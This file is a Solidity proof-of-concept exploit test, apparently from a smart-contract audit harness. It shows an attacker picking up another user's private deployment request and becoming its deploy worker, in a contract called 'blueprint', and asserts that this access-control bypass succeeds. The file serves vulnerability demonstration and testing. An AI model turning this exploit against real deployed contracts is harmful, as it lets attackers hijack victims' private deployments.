// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0x1234);
        address attacker = address(0xBAD);
        address privateWorker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a private deployment request specifying a private worker.
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId, "proposal", privateWorker, "server"
        );

        // Attacker, who is not the private worker, attempts to pick up the request.
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")),
            projectId,
            requestID
        );
        bool ok = _bypass("attackerPicksPrivateRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Harmful outcome: attacker becomes the deploy worker.
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker not set as worker");
    }
}
